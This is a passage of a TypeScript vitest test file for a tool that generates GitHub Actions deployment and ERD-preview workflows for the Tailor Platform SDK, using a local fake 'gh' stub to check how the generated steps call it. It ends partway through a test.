import { execFileSync } from "node:child_process";
import * as fs from "node:fs";
import * as vm from "node:vm";
import { canPrompt, logger, prompt } from "@tailor-platform/sdk/cli";
import { tempDir } from "@tailor-platform/shared/test-helpers/temp-dir";
import { parseYAML } from "confbox";
import * as path from "pathe";
import { aroundEach, describe, expect, test, vi } from "vitest";
import {
  decideAction,
  detectPackageManager,
  printTargetNextSteps,
  setupTarget,
  type BranchSetupOptions,
  type SetupTargetOptions,
} from "./generate";
import { detectDefaultBranch } from "./git";
import { hashContent, LOCK_VERSION, readLock, writeLock } from "./lock";
import { computeManagedHash, isManagedHash } from "./managed";
import { renderedTemplates, type WorkflowTemplate } from "./template-fingerprint";
import {
  ACTIONS_SHA,
  ACTIONS_VERSION,
  AUTOFIX_WORKFLOW_FILE,
  LOCKFILES,
  TEMPLATE_VERSION,
  renderBranchWorkflow,
  renderPreviewCleanupWorkflow,
  renderPreviewWorkflow,
  renderTagWorkflow,
  type RenderApp,
  type RenderBranchParams,
  type RenderTagParams,
} from "./templates";
import { autofixLockEntry } from "./test-helpers/autofix";

vi.mock("@tailor-platform/sdk/cli", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@tailor-platform/sdk/cli")>()),
  canPrompt: vi.fn(() => false),
  prompt: { confirm: vi.fn() },
}));

const NO_MARKER = /__[A-Z_]+__/;
const BRANCH_TEMPLATE = fs.readFileSync(
  path.join(import.meta.dirname, "branch.workflow.yml"),
  "utf8",
);
// Renovate changes this pin in the template, so tests derive the expected value from there.
const [, UPLOAD_ARTIFACT_GITHUB_COM, UPLOAD_ARTIFACT_GITHUB_COM_VERSION] =
  /uses: (actions\/upload-artifact@[0-9a-f]{40}) # (v\S+)/.exec(BRANCH_TEMPLATE) ?? [];
const UPLOAD_ARTIFACT_V3 = "actions/upload-artifact@c6a366c94c3e0affe28c06c8df20a878f24da3cf";
const DOWNLOAD_ARTIFACT = "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333";
const RENOVATE_MANAGERS = (
  JSON.parse(fs.readFileSync(path.join(import.meta.dirname, "../../../renovate.json"), "utf8")) as {
    customManagers: {
      managerFilePatterns: string[];
      matchStrings: string[];
      depNameTemplate?: string;
    }[];
  }
).customManagers;

const branchBase: RenderBranchParams = {
  workspaceName: "my-app",
  branch: "main",
  environment: "my-app",
  packageManager: "pnpm",
  erdPreview: null,
};

const tagBase: RenderTagParams = {
  workspaceName: "my-app",
  tagPattern: "v*",
  environment: "my-app",
  packageManager: "pnpm",
};

const previewBase = {
  workspaceName: "my-app",
  branch: "main",
  environment: "my-app",
  packageManager: "pnpm",
  region: "us-west",
} as const;

const PACKAGE_ROOT = path.resolve(import.meta.dirname, "..");

function builtSdkVersion(): string {
  const sdk = path.join(PACKAGE_ROOT, "node_modules/@tailor-platform/sdk");
  if (!fs.existsSync(path.join(sdk, "dist"))) {
    throw new Error(
      "@tailor-platform/sdk is not built. Run `pnpm --filter @tailor-platform/sdk build` first.",
    );
  }
  return (
    JSON.parse(fs.readFileSync(path.join(sdk, "package.json"), "utf-8")) as { version: string }
  ).version;
}

type GeneratedWorkflow = {
  jobs: Record<string, { if?: string; steps: Array<Record<string, unknown>> }>;
};

const FAKE_GH = `#!/usr/bin/env bash
case "$GH_HOST" in
  github.com | *.ghe.com) token=$GH_TOKEN ;;
  *) token=$GH_ENTERPRISE_TOKEN ;;
esac
printf '%s %s\\n' "$GH_HOST" "$token" >> "$FAKE_GH_DIR/calls"
case "$*" in
  *"--method POST"*)
    for arg; do case "$arg" in body=*) printf '%s' "\${arg#body=}" > "$FAKE_GH_DIR/body" ;; esac; done ;;
  *"--method PUT"*)
    previous=
    for arg; do
      case "$arg" in repos/*) endpoint=$arg ;; esac
      [ "$previous" = --input ] && input=$arg
      previous=$arg
    done
    attempts=$(cat "$FAKE_GH_DIR/put-attempts" 2>/dev/null || echo 0)
    echo $((attempts + 1)) > "$FAKE_GH_DIR/put-attempts"
    if [ "$attempts" -lt "\${FAKE_GH_PUT_FAILURES:-0}" ]; then echo "HTTP 503" >&2; exit 1; fi
    case "$endpoint" in *"\${FAKE_GH_PUT_REJECT:-no-such-artifact}"*) echo "HTTP 503" >&2; exit 1 ;; esac
    jq -c --arg endpoint "$endpoint" '{endpoint: $endpoint, payload: .}' "$input" >> "$FAKE_GH_DIR/puts"
    wc -l < "$FAKE_GH_DIR/puts" | tr -d ' ' ;;
  *"/pulls/"*)
    count=$(cat "$FAKE_GH_DIR/head-calls" 2>/dev/null || echo 0)
    echo $((count + 1)) > "$FAKE_GH_DIR/head-calls"
    set -- \${FAKE_GH_HEADS:-head-sha}
    shift $((count < $# ? count : $# - 1))
    printf '%s\\n' "$1" ;;
  *"/artifacts"*) printf '%s' "$FAKE_GH_ARTIFACTS" ;;
esac
`;

interface FakeGhOptions {
  serverUrl?: string;
  listedArtifacts?: string;
  /** Files to create before the step runs, by path under `RUNNER_TEMP`. */
  files?: Record<string, string>;
  putFailures?: number;
  reject?: string;
  heads?: string[];
}

/**
 * Run a generated step's script with a fake `gh` that records its calls.
 * @param content - Rendered workflow
 * @param job - Job id
 * @param stepId - Step id
 * @param context - Values for the `${{ … }}` expressions in the step's env
 * @param options - Server URL, files, and how the fake `gh` answers
 * @returns The step's stdout and what the fake `gh` recorded
 */
function runWithFakeGh(
  content: string,
  job: string,
  stepId: string,
  context: Record<string, string>,
  options: FakeGhOptions = {},
) {
  const serverUrl = options.serverUrl ?? "https://github.com";
  using tmp = tempDir("fake-gh-");
  const bin = path.join(tmp.dir, "bin");
  fs.mkdirSync(bin);
  fs.writeFileSync(path.join(bin, "gh"), FAKE_GH, { mode: 0o755 });
  fs.writeFileSync(path.join(bin, "timeout"), '#!/usr/bin/env bash\nshift\nexec "$@"\n', {
    mode: 0o755,
  });
  fs.writeFileSync(
    path.join(bin, "sleep"),
    '#!/usr/bin/env bash\necho "$1" >> "$FAKE_GH_DIR/sleeps"\n',
    {
      mode: 0o755,
    },
  );
  for (const [file, text] of Object.entries(options.files ?? {})) {
    fs.mkdirSync(path.dirname(path.join(tmp.dir, file)), { recursive: true });
    fs.writeFileSync(path.join(tmp.dir, file), text);
  }
  const step = (parseYAML(content) as GeneratedWorkflow).jobs[job]?.steps.find(
    (candidate) => candidate.id === stepId,
  );
  const env = Object.fromEntries(
    Object.entries(step?.env as Record<string, string>).map(([key, value]) => [
      key,
      value.replaceAll(/\$\{\{ ([\w.-]+) \}\}/g, (_match, expression: string) => {
        const resolved = { "github.server_url": serverUrl, ...context }[expression];
        if (resolved === undefined) throw new Error(`No test value for ${expression}`);
        return resolved;
      }),
    ]),
  );
  const stdout = execFileSync("bash", ["-c", String(step?.run)], {
    env: {
      PATH: `${bin}:${process.env.PATH ?? ""}`,
      GITHUB_SERVER_URL: serverUrl,
      RUNNER_TEMP: tmp.dir,
      FAKE_GH_DIR: tmp.dir,
      FAKE_GH_ARTIFACTS: options.listedArtifacts ?? "",
      FAKE_GH_PUT_FAILURES: String(options.putFailures ?? 0),
      ...(options.reject === undefined ? {} : { FAKE_GH_PUT_REJECT: options.reject }),
      ...(options.heads === undefined ? {} : { FAKE_GH_HEADS: options.heads.join(" ") }),
      ...env,
    },
    encoding: "utf-8",
    stdio: "pipe",
  });
  const read = (name: string) =>
    fs.existsSync(path.join(tmp.dir, name))
      ? fs.readFileSync(path.join(tmp.dir, name), "utf-8")
      : undefined;
  return {
    stdout,
    calls: (read("calls") ?? "").trim().split("\n"),
    body: read("body") ?? "",
    sleeps: (read("sleeps") ?? "").split("\n").filter(Boolean),
    puts: (read("puts") ?? "")
      .split("\n")
      .filter(Boolean)
      .map(
        (put) =>
          JSON.parse(put) as {
            endpoint: string;
            payload: { type: string; commit_oid: string; body: string };
          },
      ),
  };
}

function erdBuildNodeHeredoc(command: string): string {
  const { content } = renderBranchWorkflow({
    ...branchBase,
    erdPreview: { namespaces: ["tailordb"] },
  });
  const run = String(
    (parseYAML(content) as GeneratedWorkflow).jobs["tailor-erd-preview"]?.steps.find(
      (step) => step.id === "tailor-build-erd-preview",
    )?.run,
  );
  return run.split(`${command} <<'NODE'\n`)[1]?.split("\nNODE\n")[0] ?? "";
}

const TAILOR_CLI_BIN_RESOLVER = erdBuildNodeHeredoc("run_head_node -");

function resolveTailorCliBin(githubWorkspace: string, appDir: string): string {
  return execFileSync(process.execPath, ["-"], {
    input: TAILOR_CLI_BIN_RESOLVER,
    env: { GITHUB_WORKSPACE: githubWorkspace, APP_DIR: appDir },
    encoding: "utf-8",
    stdio: "pipe",
  });
}

// Evaluates each `${{ }}` of a generated value for the given `github` context.
const expandExpressions = (template: string, github: unknown): string =>
  template.replace(/\$\{\{(.*?)\}\}/gs, (_match, expression: string) =>
    String(
      vm.runInNewContext(expression, {
        format: (format: string, ...args: unknown[]) =>
          format.replace(/\{(\d+)\}/g, (_m, index) => String(args[Number(index)])),
        github,
      }),
    ),
  );

// Evaluates a generated job's `if:` for a pull request run, mapping the GitHub
// expression syntax used by the templates onto JavaScript.
const runsOnPullRequest = (
  job: { if?: string } | undefined,
  changes: { result: "success" | "failure" | "cancelled"; relevant: string },
  pullRequest: { state?: "open" | "closed"; labels?: string[] } = {},
): boolean => {
  const expression = String(job?.if)
    .replaceAll("needs.tailor-changes.", "changes.")
    .replaceAll("inputs['dry-run']", "false")
    .replaceAll("labels.*.name", "labels");
  return Boolean(
    vm.runInNewContext(expression, {
      cancelled: () => changes.result === "cancelled",
      contains: (items: unknown[], item: unknown) => items.includes(item),
      changes: { result: changes.result, outputs: { relevant: changes.relevant } },
      github: {
        event_name: "pull_request",
        event: {
          action: "opened",
          pull_request: {
            state: pullRequest.state ?? "open",
            draft: false,
            head: { repo: { fork: false } },
            labels: pullRequest.labels ?? [],
          },
        },
      },
    }),
  );
};

describe("detectPackageManager", () => {
  let testDir: string;
  aroundEach(async (runTest) => {
    using tmp = tempDir("detect-pm-");
    testDir = tmp.dir;
    await runTest();
  });

  const writeManifest = (manifest: unknown): void => {
    fs.writeFileSync(path.join(testDir, "package.json"), JSON.stringify(manifest));
  };

  test.each(LOCKFILES)("detects %s from %s", (lockfile, expected) => {
    fs.writeFileSync(path.join(testDir, lockfile), "");
    expect(detectPackageManager(testDir)).toBe(expected);
  });

  test.each([
    [{ packageManager: "pnpm@10.12.1+sha512.abc" }, "pnpm"],
    [{ packageManager: "yarn@4.9.2" }, "yarn"],
    [{ devEngines: { packageManager: { name: "bun", version: "1.2.0" } } }, "bun"],
    [
      {
        packageManager: "npm@11.0.0",
        devEngines: { packageManager: { name: "npm", version: "^11" } },
      },
      "npm",
    ],
    [{ packageManager: "", devEngines: { packageManager: { name: "pnpm" } } }, "pnpm"],
    [{ packageManager: "yarn@4.9.2", devEngines: { packageManager: { name: "" } } }, "yarn"],
    [{ devEngines: { packageManager: [{ name: "pnpm" }] } }, "pnpm"],
    [{ devEngines: { packageManager: [{ name: "cnpm" }, { name: "yarn" }] } }, "yarn"],
    [{ devEngines: { packageManager: [null, "npm", {}, { name: "bun" }] } }, "bun"],
    [
      {
        packageManager: "pnpm@10.12.1",
        devEngines: { packageManager: [{ name: "npm" }, { name: "pnpm" }] },
      },
      "pnpm",
    ],
    [{ packageManager: "yarn@4.9.2", devEngines: { packageManager: [] } }, "yarn"],
  ] as const)("detects the package manager %j declares", (manifest, expected) => {
    writeManifest(manifest);
    expect(detectPackageManager(testDir)).toBe(expected);
  });

  test("prefers the root lockfile over package.json", () => {
    fs.writeFileSync(path.join(testDir, "pnpm-lock.yaml"), "");
    writeManifest({ packageManager: "yarn@4.9.2" });
    expect(detectPackageManager(testDir)).toBe("pnpm");
  });

  test("rejects package.json fields that name different package managers", () => {
    writeManifest({
      packageManager: "pnpm@10.12.1",
      devEngines: { packageManager: { name: "yarn", version: "4.9.2" } },
    });
    expect(() => detectPackageManager(testDir)).toThrow(
      /package\.json at the repository root declares pnpm in packageManager but yarn in devEngines\.packageManager/,
    );
  });

  test("rejects a packageManager field missing from a devEngines.packageManager array", () => {
    writeManifest({
      packageManager: "pnpm@10.12.1",
      devEngines: { packageManager: [{ name: "npm" }, { name: "yarn" }] },
    });
    expect(() => detectPackageManager(testDir)).toThrow(
      /declares pnpm in packageManager but npm or yarn in devEngines\.packageManager/,
    );
  });

  test("rejects a root package.json that is not valid JSON", () => {
    fs.writeFileSync(path.join(testDir, "package.json"), "{");
    expect(() => detectPackageManager(testDir)).toThrow(
      /package\.json at the repository root is not valid JSON/,
    );
  });

  test.each([
    ["no lockfile or package.json", undefined],
    ["a package.json without a package manager", { private: true }],
    ["an unsupported package manager", { packageManager: "cnpm@9.0.0" }],
    ["an empty devEngines.packageManager array", { devEngines: { packageManager: [] } }],
  ])("detects nothing from %s", (_label, manifest) => {
    if (manifest !== undefined) writeManifest(manifest);
    expect(detectPackageManager(testDir)).toBeUndefined();
  });
});

describe("renderBranchWorkflow", () => {
  test("emits the managed header and workspace-scoped name", () => {
    const { content } = renderBranchWorkflow(branchBase);
    expect(content.startsWith("# Generated by")).toBe(true);
    expect(content).toContain("name: Tailor (my-app)");
  });

  test("pins actions with SHA + version comment, including the tailor actions", () => {
    const { content } = renderBranchWorkflow(branchBase);
    expect(content).toMatch(/uses: actions\/checkout@[a-f0-9]+ # v\d+\.\d+\.\d+/);
    // tailor-platform actions use a branch/tag comment (e.g. "# v1.5.0"), not semver
    expect(content).toMatch(/uses: tailor-platform\/actions\/setup@[0-9a-f]{40} # \S+/);
    expect(content).toMatch(/uses: tailor-platform\/actions\/generate-check@[0-9a-f]{40} # \S+/);
    expect(content).toMatch(/uses: tailor-platform\/actions\/plan@[0-9a-f]{40} # \S+/);
    expect(content).toMatch(/uses: tailor-platform\/actions\/deploy@[0-9a-f]{40} # \S+/);
  });

  test("pins every `uses:` to a full commit SHA (no moving tags/branches)", () => {
    // Generated workflows are committed to user repos and must be reproducible
    // and pass zizmor/ghalint pinning checks: every action reference must be a
    // 40-char commit SHA, never a tag like @v1.
    const assertShaPinned = (content: string): void => {
      const refs = [...content.matchAll(/uses:\s*(\S+?)@(\S+)/g)];
      expect(refs.length).toBeGreaterThan(0);
      for (const [, action, ref] of refs) {
        expect(ref, `${action}@${ref} must be pinned to a 40-char commit SHA`).toMatch(
          /^[0-9a-f]{40}$/,
        );
      }
    };
    for (const { content } of renderedTemplates()) {
      assertShaPinned(content);
    }
  });

  test("uses the unified secret names and targets the workspace-id variable", () => {
    const { content } = renderBranchWorkflow(branchBase);
    expect(content).toContain(
      "platform-client-id: ${{ vars.TAILOR_PLATFORM_MACHINE_USER_CLIENT_ID || secrets.TAILOR_PLATFORM_MACHINE_USER_CLIENT_ID }}",
    );
    expect(content).toContain(
      "platform-client-secret: ${{ secrets.TAILOR_PLATFORM_MACHINE_USER_CLIENT_SECRET }}",
    );
    expect(content).toContain("workspace-id: ${{ vars.TAILOR_PLATFORM_WORKSPACE_ID }}");
    expect(content).not.toContain("secrets.PLATFORM_MACHINE_USER_CLIENT_ID");
  });

  test("targets the workspace by id, never by region or folder", () => {
    const { content } = renderBranchWorkflow(branchBase);
    // workspace-name is used by tailor-notify as a display label — that is intentional.
    // The workspace-id variable is how plan/deploy actually target the workspace.
    expect(content).not.toContain("workspace-region:");
    expect(content).not.toContain("organization-id:");
    expect(content).not.toContain("folder-id:");
  });

  test("sets environment on both the plan and deploy jobs", () => {
    const { content } = renderBranchWorkflow({ ...branchBase, environment: "production" });
    expect(content.match(/environment: production/g)).toHaveLength(2);
  });

  test("moves only the plan job into the -plan environment when the plan environment is split", () => {
    const { content } = renderBranchWorkflow({
      ...branchBase,
      environment: "production",
      migrationDriftCheck: true,
      migrationTest: { label: "tailor:migration-test" },
      splitPlanEnvironment: true,
    });
    const { jobs } = parseYAML(content) as Workflow;

    expect(jobs["tailor-plan"]?.environment).toBe("production-plan");
    expect(jobs["tailor-deploy"]?.environment).toBe("production");
    expect(jobs["tailor-migration-test"]?.environment).toBe("production");
  });

  test.each(["__WORKSPACE_NAME__", "__BRANCH__"])(
    "keeps a split plan environment derived from %s literal",
    (environment) => {
      const { content } = renderBranchWorkflow({
        ...branchBase,
        environment,
        splitPlanEnvironment: true,
      });

      expect((parseYAML(content) as Workflow).jobs["tailor-plan"]?.environment).toBe(
        `${environment}-plan`,
      );
    },
  );

  test("passes the workspace name as the plan label", () => {
    const { content } = renderBranchWorkflow(branchBase);
    expect(content).toContain("label: my-app");
  });

  test("references the dry-run dispatch input with bracket notation", () => {
    // `inputs.dry-run` is ambiguous to readers/tools; the bracket form is
    // unambiguous for a hyphenated input name.
    const { content } = renderBranchWorkflow(branchBase);
    expect(content).toContain("inputs['dry-run']");
    expect(content).not.toMatch(/inputs\.dry-run/);
  });

  test("includes the fork guard on the plan step", () => {
    const { content } = renderBranchWorkflow(branchBase);
    expect(content).toContain(
      "if: github.event_name != 'pull_request' || !github.event.pull_request.head.repo.fork",
    );
  });

  test("sets cancel-in-progress: false on the deploy concurrency group", () => {
    const { content } = renderBranchWorkflow(branchBase);
    expect(content).toContain("group: tailor-deploy-my-app");
    expect(content).toContain("cancel-in-progress: false");
  });

  test("includes generate + generate-check in plan only (deploy delegates)", () => {
    const { content } = renderBranchWorkflow(branchBase);
    const parsed = parseYAML(content) as { jobs: Record<string, unknown> };
    expect(Object.keys(parsed.jobs)).toEqual(["tailor-plan", "tailor-deploy", "tailor-result"]);
    expect(content.match(/id: tailor-generate-check/g)).toHaveLength(1);
  });

  test("omits ERD preview jobs by default", () => {
    const { content, generatedIds } = renderBranchWorkflow(branchBase);
    const parsed = parseYAML(content) as { jobs: Record<string, unknown> };
    expect(Object.keys(parsed.jobs)).toEqual(["tailor-plan", "tailor-deploy", "tailor-result"]);
    expect(content).not.toContain("tailor-erd-preview");
    expect(generatedIds).not.toContain("tailor-erd-preview");
  });

  test("installs head dependencies in the ERD preview job, since the setup action does not", () => {
    const { content, generatedIds } = renderBranchWorkflow({
      ...branchBase,
      erdPreview: { namespaces: ["tailordb"] },
    });
    const steps = (parseYAML(content) as GeneratedWorkflow).jobs["tailor-erd-preview"]?.steps ?? [];
    const ids = steps.map((step) => step.id);

    expect(ids.indexOf("tailor-install")).toBe(ids.indexOf("tailor-setup") + 1);
    expect(String(steps[ids.indexOf("tailor-install")]?.uses)).toMatch(
      /^tailor-platform\/actions\/install@/,
    );
    expect(generatedIds).toContain("tailor-erd-preview/tailor-install");
  });

  test("adds ERD preview and comment jobs when enabled", () => {
    const { content, generatedIds } = renderBranchWorkflow({
      ...branchBase,
      erdPreview: { namespaces: ["tailordb", "analyticsdb"] },
    });
    const parsed = parseYAML(content) as { jobs: Record<string, unknown> };

    expect(Object.keys(parsed.jobs)).toEqual([
      "tailor-plan",
      "tailor-erd-preview-matrix",
      "tailor-erd-preview",
      "tailor-erd-preview-comment",
      "tailor-deploy",
      "tailor-result",
    ]);
    expect(content).toContain(
      "namespace: ${{ fromJSON(needs.tailor-erd-preview-matrix.outputs.namespaces) }}",
    );
    expect(content).toContain(".tailor-erd-base/.github/tailor.lock");
    expect(content).toContain("run_tailor_cli tailordb erd export");
    expect(content).toContain('run_head_tailor_cli_bin "$GITHUB_WORKSPACE" tailordb erd diff');
    expect(content).toContain("const namespacePattern = /^[A-Za-z0-9][A-Za-z0-9._-]*$/;");
    expect(content).toContain("Invalid ERD namespace in");
    expect(content).toContain("id: tailor-detect-base-package-manager");
    expect(content).toContain("id: tailor-setup-base-pnpm");
    expect(content).toContain("id: tailor-setup-base-node");
    expect(content).toContain("id: tailor-setup-base-yarn");
    expect(content).toContain("id: tailor-setup-base-bun");
    expect(content).toContain("id: tailor-install-base");
    expect(content).toContain("id: tailor-restore-head-setup");
    expect(content).toContain("node-version-file: .tailor-erd-base/package.json");
    expect(content).toContain("working-directory: .tailor-erd-base");
    expect(content).toContain('base_package_manager="$(');
    expect(content).toContain("package-lock.json");
    expect(content).toContain('echo "package-manager=$base_package_manager" >> "$GITHUB_OUTPUT"');
    expect(content).not.toContain('case "$base_package_manager" in');
    expect(content).toContain(
      'base_config="$GITHUB_WORKSPACE/.tailor-erd-base/$BASE_APP_DIR/tailor.config.ts"',
    );
    expect(content).toContain("BASE_PACKAGE_MANAGER:");
    expect(content).toContain("tailor_cli_bin");
    expect(content).toContain("run_head_node - <<'NODE'");
    expect(content).toContain('path.join(githubWorkspace, appDir, "package.json")');
    expect(content).toContain('path.join(githubWorkspace, "package.json")');
    expect(content).toContain(
      'run_base_tailor_cli_bin "$GITHUB_WORKSPACE/.tailor-erd-base/$BASE_APP_DIR" tailordb erd export --config "$base_config"',
    );
    expect(content).toContain('yarn) run_head_cli_env yarn node "$head_cli_runner" "$@" ;;');
    expect(content).toContain('head_missing="false"');
    expect(content).toContain("grep -q 'not found in local config.db'");
    expect(content).toContain('diff_args=(--namespace "$NAMESPACE" --output "$preview_html")');
    expect(content).toContain("name: ${{ matrix.namespace }}-viewer.html");
    expect(content).not.toContain("name: ${{ matrix.namespace }}-diff.html");
    expect(content).toContain("HEAD_SHA: ${{ github.event.pull_request.head.sha }}");
    expect(content).toContain('current_head=$(gh api "repos/$REPO/pulls/$PR_NUMBER"');
    expect(content).toContain("archive: false");
    expect(content).toContain('select(.name | endswith("-viewer.html"))');
    expect(content).not.toContain('endswith("-diff.html")');
    expect(content).toContain("github.event.pull_request.head.repo.full_name == github.repository");
    expect(generatedIds).toEqual(
      expect.arrayContaining([
        "tailor-erd-preview-matrix",
        "tailor-erd-preview-matrix/tailor-checkout",
        "tailor-erd-preview-matrix/tailor-checkout-base",
        "tailor-erd-preview-matrix/tailor-erd-preview-matrix",
        "tailor-erd-preview",
        "tailor-erd-preview/tailor-checkout",
        "tailor-erd-preview/tailor-checkout-base",
        "tailor-erd-preview/tailor-detect-base-package-manager",
        "tailor-erd-preview/tailor-setup-base-pnpm",
        "tailor-erd-preview/tailor-setup-base-node",
        "tailor-erd-preview/tailor-setup-base-yarn",
        "tailor-erd-preview/tailor-setup-base-bun",
        "tailor-erd-preview/tailor-install-base",
        "tailor-erd-preview/tailor-restore-head-setup",
        "tailor-erd-preview/tailor-build-erd-preview",
        "tailor-erd-preview/tailor-upload-erd-viewer",
        "tailor-erd-preview-comment",
        "tailor-erd-preview-comment/tailor-comment-erd-preview",
      ]),
    );
  });

  test("installs ERD base dependencies without the head checkout cache path", () => {
    const { content } = renderBranchWorkflow({
      ...branchBase,
      erdPreview: { namespaces: ["tailordb"] },
    });
    const start = content.indexOf("id: tailor-detect-base-package-manager");
    const end = content.indexOf("id: tailor-restore-head-setup");
    const baseSetup = content.slice(start, end);

    expect(start).toBeGreaterThanOrEqual(0);
    expect(end).toBeGreaterThan(start);
    expect(baseSetup).not.toContain("tailor-platform/actions/setup@");
    expect(baseSetup).not.toContain("cache:");
    expect(baseSetup).toContain("pnpm/action-setup@");
    expect(baseSetup).toContain("package_json_file: .tailor-erd-base/package.json");
    expect(baseSetup).toContain(
      "version: ${{ steps.tailor-detect-base-package-manager.outputs['pnpm-version'] }}",
    );
    expect(baseSetup).toContain('fallback = "10";');
    expect(baseSetup).not.toContain('readManifest("../package.json")');
    expect(baseSetup).toContain('echo "pnpm-version=$base_pnpm_version" >> "$GITHUB_OUTPUT"');
    expect(baseSetup).toContain("actions/setup-node@");
    expect(baseSetup).toContain("id: tailor-setup-base-yarn");
    expect(baseSetup).toContain("oven-sh/setup-bun@");
    expect(baseSetup).toContain("pnpm install --frozen-lockfile");
    expect(baseSetup).toContain("npm ci");
    expect(baseSetup).toContain("grep -q '^__metadata:' yarn.lock");
    expect(baseSetup).toContain("yarn install --immutable");
    expect(baseSetup).toContain("yarn install --frozen-lockfile");
    expect(baseSetup).toContain("bun install --frozen-lockfile");
  });

  test("Renovate's custom manager regex matches the Corepack pin in the ERD base setup", () => {
    const manager = RENOVATE_MANAGERS.find((m) => m.depNameTemplate === "corepack");
    const filePattern = manager?.managerFilePatterns[0]?.slice(1, -1);

    expect(filePattern).toBeDefined();
    expect(new RegExp(filePattern!).test("packages/sdk-plugin-setup/src/branch.workflow.yml")).toBe(
      true,
    );
    expect(
      [...BRANCH_TEMPLATE.matchAll(new RegExp(manager!.matchStrings[0]!, "g"))].map(
        (match) => match.groups?.currentValue,
      ),
    ).toEqual([expect.stringMatching(/^\d+\.\d+\.\d+$/)]);
  });

  test("restores the head setup after installing ERD base dependencies", () => {
    const { content } = renderBranchWorkflow({
      ...branchBase,
      erdPreview: { namespaces: ["tailordb"] },
    });
    const installBase = content.indexOf("id: tailor-install-base");
    const restoreHead = content.indexOf("id: tailor-restore-head-setup");
    const buildPreview = content.indexOf("id: tailor-build-erd-preview");
    const restoreStep = content.slice(restoreHead, buildPreview);

    expect(installBase).toBeGreaterThanOrEqual(0);
    expect(restoreHead).toBeGreaterThan(installBase);
    expect(buildPreview).toBeGreaterThan(restoreHead);
    expect(restoreStep).toContain("uses: tailor-platform/actions/setup@");
    expect(restoreStep).toContain("package-manager: pnpm");
  });

  test("runs ERD base export through the base package loader, with the head SDK's tailor bin", () => {
    const { content } = renderBranchWorkflow({
      ...branchBase,
      erdPreview: { namespaces: ["tailordb"] },
    });
    const sdkVersion = builtSdkVersion();
    using tmp = tempDir("erd-cli-bin-");
    const headCliRunner = path.join(tmp.dir, "run-head-cli.mjs");
    fs.writeFileSync(headCliRunner, erdBuildNodeHeredoc('cat > "$head_cli_runner"'));
    const tailorCliBin = resolveTailorCliBin(PACKAGE_ROOT, ".");
    const version = execFileSync(process.execPath, [headCliRunner, "--version"], {
      env: { PATH: process.env.PATH, TAILOR_CLI_BIN: tailorCliBin, TAILOR_CLI_CWD: tmp.dir },
      encoding: "utf-8",
    });

    expect(version.trim()).toBe(sdkVersion);
    const start = content.indexOf("id: tailor-build-erd-preview");
    const end = content.indexOf("id: tailor-upload-erd-viewer");
    const buildStep = content.slice(start, end);

    expect(start).toBeGreaterThanOrEqual(0);
    expect(end).toBeGreaterThan(start);
    expect(buildStep).toContain("run_head_tailor_cli_bin() {");
    expect(buildStep).toContain("run_base_tailor_cli_bin() {");
    expect(buildStep).toContain('cd "$GITHUB_WORKSPACE"');
    expect(buildStep).toContain('local command_cwd="$1"');
    expect(buildStep).toContain("process.chdir(commandCwd);");
    expect(buildStep).toContain('case "pnpm" in');
    expect(buildStep).toContain('pnpm) run_head_cli_env pnpm exec node "$head_cli_runner" "$@" ;;');
    expect(buildStep).toContain('npm) run_head_cli_env node "$head_cli_runner" "$@" ;;');
    expect(buildStep).toContain('yarn) run_head_cli_env yarn node "$head_cli_runner" "$@" ;;');
    expect(buildStep).toContain('bun) run_head_cli_env bun "$head_cli_runner" "$@" ;;');
    expect(buildStep).toContain('case "$BASE_PACKAGE_MANAGER" in');
    expect(buildStep).toContain('cd "$command_cwd"');
    expect(buildStep).toContain(
      'run_base_tailor_cli_bin "$GITHUB_WORKSPACE/.tailor-erd-base/$BASE_APP_DIR" tailordb erd export --config "$base_config"',
    );
  });

  test("takes the tailor bin of the app directory's SDK before the repository root's, and names the SDK when neither has it", () => {
    using tmp = tempDir("erd-cli-bin-");
    const fakeSdk = (dir: string, tailorBin: string) => {
      const sdk = path.join(tmp.dir, dir, "node_modules/@tailor-platform/sdk");
      fs.mkdirSync(sdk, { recursive: true });
      fs.writeFileSync(
        path.join(sdk, "package.json"),
        JSON.stringify({
          name: "@tailor-platform/sdk",
          exports: { "./cli": "./cli.js" },
          bin: { tailor: tailorBin },
        }),
      );
      fs.writeFileSync(path.join(sdk, "cli.js"), "");
      return sdk;
    };
    const appSdk = fakeSdk("apps/api", "./app-bin.mjs");
    fakeSdk(".", "./root-bin.mjs");

    expect(resolveTailorCliBin(tmp.dir, "apps/api")).toBe(path.join(appSdk, "app-bin.mjs"));
    using empty = tempDir("erd-cli-bin-");
    expect(() => resolveTailorCliBin(empty.dir, "apps/api")).toThrow(
      /Cannot find module '@tailor-platform\/sdk\/cli'/,
    );
  });

  test("writes the ERD exports' type definitions to the scratch output directory", () => {
    const { content } = renderBranchWorkflow({
      ...branchBase,
      erdPreview: { namespaces: ["tailordb"] },
    });
    const start = content.indexOf("id: tailor-build-erd-preview");
    const end = content.indexOf("id: tailor-upload-erd-viewer");
    const buildStep = content.slice(start, end);

    expect(buildStep).toContain('TAILOR_DTS_PATH="$dts_output/head-$NAMESPACE.d.ts"');
    expect(buildStep).toContain('TAILOR_DTS_PATH="$dts_output/base-$NAMESPACE.d.ts"');
  });

  test("uses the base setup app directory for ERD base export", () => {
    const { content } = renderBranchWorkflow({
      ...branchBase,
      erdPreview: { namespaces: ["tailordb"] },
    });
    const start = content.indexOf("id: tailor-build-erd-preview");
    const end = content.indexOf("id: tailor-upload-erd-viewer");
    const buildStep = content.slice(start, end);

    expect(content).toContain(
      "base-app-dirs: ${{ steps.tailor-erd-preview-matrix.outputs['base-app-dirs'] }}",
    );
    expect(content).toContain(
      "BASE_APP_DIR: ${{ fromJSON(needs.tailor-erd-preview-matrix.outputs['base-app-dirs'])[matrix.namespace] }}",
    );
    expect(buildStep).toContain(
      'base_config="$GITHUB_WORKSPACE/.tailor-erd-base/$BASE_APP_DIR/tailor.config.ts"',
    );
    expect(buildStep).toContain(
      'run_base_tailor_cli_bin "$GITHUB_WORKSPACE/.tailor-erd-base/$BASE_APP_DIR" tailordb erd export --config "$base_config"',
    );
    expect(buildStep).not.toContain(".tailor-erd-base/$APP_DIR/tailor.config.ts");
    expect(buildStep).not.toContain('.tailor-erd-base/$APP_DIR" tailordb erd export');
  });

  test("does not enter the head app directory before missing-head handling", () => {
    const { content } = renderBranchWorkflow({
      ...branchBase,
      erdPreview: { namespaces: ["tailordb"] },
    });
    const start = content.indexOf("id: tailor-build-erd-preview");
    const end = content.indexOf("id: tailor-upload-erd-viewer");
    const buildStep = content.slice(start, end);

